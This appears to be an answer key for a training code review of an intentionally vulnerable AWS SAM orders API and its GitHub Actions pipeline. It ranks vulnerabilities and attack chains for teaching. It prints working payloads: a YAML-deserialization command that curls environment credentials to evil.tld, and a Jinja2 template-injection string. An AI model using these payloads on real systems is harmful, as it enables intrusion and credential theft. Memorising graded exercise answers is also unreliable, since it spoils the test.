# Code review #05: SAM orders API + GitHub Actions deploy (answer key)

Files: [template](sam_deploy_05_template.yaml), [app](sam_deploy_05_app.py), [pipeline](sam_deploy_05_pipeline.yaml)

Setup: an orders API (API Gateway, Lambdas, DynamoDB, S3, SQS) deployed by a GitHub Actions workflow that assumes `DeployRole` from #04 (`cloudformation:*`, `iam:CreateRole`, `iam:AttachRolePolicy`, `iam:PassRole` on `*`).

Method: (1) what is reachable with no credentials, (2) what each role can do if its code is exploited, (3) who can change what gets deployed.

## Findings, ordered by priority

| # | Where | Vulnerability | CWE / technique | Who can reach it | Severity |
|---|---|---|---|---|---|
| 1 | pipeline | `pull_request_target` + checkout of PR head + `id-token: write`: fork code runs `pip install`/`sam build` with the OIDC token, assumes DeployRole, mints an admin role | 94, 269 ("pwn request") | Anyone who can open a fork PR | Critical |
| 2 | app `/webhook` | `yaml.load(..., Loader=yaml.Loader)` = unauthenticated RCE. Payload: `!!python/object/apply:os.system ["curl https://evil.tld/?d=$(env\|base64 -w0)"]`. Env holds the role's `AWS_*` creds | 502 | Internet (`Authorizer: NONE`) | Critical |
| 3 | `worker` + `JobsQueuePolicy` + `WorkerFunction` | `pickle.loads` on SQS body, queue `Principal: '*'` SendMessage, function has AdministratorAccess. Needs the queue URL (random suffix), or any AWS principal e.g. stolen creds from #2 | 502, 732 | Any AWS principal knowing the URL | Critical |
| 4 | `authorizer` | Any `Bearer <string>` is a valid user (name = token); `changeme` default = admin; `==` compare; token logged | 287, 1188, 208, 532 | Internet | High |
| 5 | `POST /orders` | Jinja2 SSTI: `Template("<h1>Thanks " + user + ...)`. Payload in `note`: `{{ cycler.__init__.__globals__.os.popen('env').read() }}` | 1336 | Any bearer-string user | High |
| 6 | `ExportFunction` | `FunctionUrlConfig: AuthType NONE` + `ddb.scan()` returns the whole table | 306, 200 | Internet | High |
| 7 | `OrdersFunction` role + Globals | `dynamodb:*`, `s3:*`, `secretsmanager:GetSecretValue`, `kms:Decrypt` on `*`; makes #2 and #5 worse | 732 | Anyone exploiting the function | High |
| 8 | Outputs, Parameters | No `NoEcho`; `Config` output prints token + DB password; `Export` shares them; secrets in env vars; `{{resolve:ssm:}}` stored in plaintext in Lambda config | 312, 798 | `DescribeStacks` / `GetFunctionConfiguration` | High |
| 9 | `ReportsBucket` + policy | PublicRead ACL, PAB all false, anonymous `PutObject`, `s3:*` to `PartnerAccountId` (default `'*'`), no TLS condition; stored XSS via `ACL=public-read` HTML | 732, 79 | Internet | High |
| 10 | `/reports/{name}`, `GET /orders` | IDOR: guessable ms-timestamp IDs, no ownership check, scan returns all users' orders. (S3 keys are flat, so this is not path traversal) | 639, 330 | Internet / any user | Medium |
| 11 | `POST /orders` | `user`, `role`, `price` from body; negative `qty` raises stock; TOCTOU read-then-write on stock | 639, 840, 362 | Any user | Medium |
| 12 | pipeline | Script injection via `pull_request.title`, `head_ref`, `inputs.*` in `run:`; secrets expanded into command lines | 78 | PR author / dispatcher | High |
| 13 | pipeline | `--no-confirm-changeset` + `CAPABILITY_NAMED_IAM`/`AUTO_EXPAND`, no protected environment, deploys prod on PR events; actions on `@main` / tags, not SHAs; workflow-level `contents: write` | 829, 732 | Anyone triggering the workflow | High |
| 14 | `/admin/*`, `MethodSettings` | `/admin/debug` dumps env; `DataTraceEnabled` + `log.info(event)` log Authorization headers; no role check in code; API key is not auth | 200, 532, 862 | Any user / log readers | Medium |
| 15 | template | Third-party unpinned layer from account `210987654321`; `Timeout 900`/3008 MB with no throttling (denial of wallet); no DLQ, SSE, PITR or retain policy; CORS `*` (low: bearer header, not cookies) | 829, 400 | Supply chain / internet | Low-Medium |

## Chains

1. Fork PR, then the pipeline runs attacker code, then OIDC into DeployRole, then `CreateRole` + `AttachRolePolicy` = account takeover (#1, plus the org-wide `sub` from #04).
2. Unauthenticated YAML RCE (#2) gives `OrdersFunction` creds, which can send a pickle to the open queue (#3) and run as AdministratorAccess = full takeover from the internet.
3. Any bearer string passes the authorizer (#4), then SSTI RCE (#5), then the same pivot.
4. Public Function URL (#6) and guessable report IDs (#10) = full data breach with no creds.

## Notes on common misreads

- CORS is not CSRF. Auth is a bearer header, so nothing is ridden cross-site; `AllowOrigin '*'` with `AllowCredentials` is also rejected by browsers.
- `HttpMethod: '*'` in `MethodSettings` is a logging scope, not a permission.
- `export()` dumps the DynamoDB table, not logs; the authorizer's logs are a different log group.
- The deploy's `Notify` step posts to Slack, not the API's `/webhook`.
- `ssm-secure` dynamic references are not supported for Lambda environment variables; fetch secrets at runtime instead.
